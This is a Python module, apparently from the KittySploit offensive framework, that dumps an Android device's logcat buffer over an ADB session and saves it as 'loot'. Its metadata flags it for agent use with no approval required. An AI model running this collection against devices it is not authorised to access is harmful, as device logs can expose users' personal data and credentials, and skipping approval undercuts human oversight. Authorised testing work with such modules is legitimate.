#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Pull a bounded logcat buffer from the device."""

import os

from kittysploit import *
from lib.post.adb.session import AdbSessionMixin


class Module(Post, AdbSessionMixin):
    __info__ = {
        "name": "ADB Logcat Snapshot",
        "description": "Dump the tail of logcat (optionally filter by tag substring)",
        "author": "KittySploit Team",
        "session_type": SessionType.ANDROID,
        "tags": ["android", "adb", "logcat", "gather", "post"],
        "agent": {"risk": "passive", "approval_required": False, "produces": ["loot"]},
    }

    lines = OptInteger(120, "Number of log lines (logcat -t)", False)
    tag_filter = OptString("", "Keep lines containing this substring", False)
    level = OptString("", "Optional log level flag (V/D/I/W/E)", False)
    save_loot = OptString("", "Optional local path to save full capture", False)

    def run(self):
        n = max(10, int(self.lines or 120))
        parts = ["logcat", "-d", "-t", str(n)]
        lvl = str(self.level or "").strip().upper()
        if lvl in ("V", "D", "I", "W", "E"):
            parts.extend(["*:" + lvl])
        raw = self.adb_run(" ".join(parts))
        filt = str(self.tag_filter or "").strip()
        body = raw
        if filt:
            body = "\n".join(ln for ln in raw.splitlines() if filt in ln)

        print_info("=" * 80)
        print_status(f"Logcat snapshot ({len(body.splitlines())} line(s))")
        preview = body.strip()[:6000]
        if preview:
            print_info(preview)
        else:
            print_warning("Empty logcat output (logd restricted or buffer cleared)")

        loot = str(self.save_loot or "").strip()
        if loot:
            path = os.path.abspath(loot)
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "w", encoding="utf-8", errors="replace") as fh:
                fh.write(body)
            print_success(f"Saved: {path}")

        print_success("Logcat snapshot complete")
        return True